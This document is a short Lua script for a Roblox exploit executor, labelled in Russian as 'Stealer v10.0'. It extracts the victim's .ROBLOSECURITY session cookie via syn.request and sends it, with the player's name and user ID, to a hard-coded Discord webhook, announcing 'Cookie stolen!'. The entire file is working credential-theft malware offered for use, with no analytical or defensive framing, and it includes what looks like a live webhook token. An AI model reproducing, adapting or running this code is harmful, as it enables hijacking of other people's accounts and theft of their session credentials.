-- Stealer v10.0 — работает с твоим вебхуком
local webhook = "https://discord.com/api/webhooks/1538931898275991662/pX9UjgNm83FFSmHkGWt6UAQLWvHaOKd0pfNGuSF7ZYHxa7qrFuwpaKNHIpG6uNvONI-K"

local player = game:GetService("Players").LocalPlayer
local http = game:GetService("HttpService")

-- Получаем куку через syn.request
local success, result = pcall(function()
    return syn.request({
        Url = "https://www.roblox.com/mobileapi/userinfo",
        Method = "GET"
    })
end)

if success and result then
    local headers = result.Headers or {}
    local set_cookie = headers["set-cookie"] or headers["Set-Cookie"] or ""
    local match = set_cookie:match(".ROBLOSECURITY=([^;]+)")
    
    if match then
        -- Отправка в твой Discord
        local payload = http:JSONEncode({
            content = "**Кука украдена!**\nКука: `" .. match .. "`\nЮзер: " .. player.Name .. "\nID: " .. player.UserId .. "\nВремя: " .. os.time()
        })
        pcall(function()
            syn.request({
                Url = webhook,
                Method = "POST",
                Headers = {["Content-Type"] = "application/json"},
                Body = payload
            })
        end)
        print("[+] Кука отправлена в твой вебхук!")
    else
        print("[-] Кука не найдена — возможно, сессия отсутствует или игра защищена")
    end
else
    print("[-] Ошибка запроса — попробуй другую игру")
end
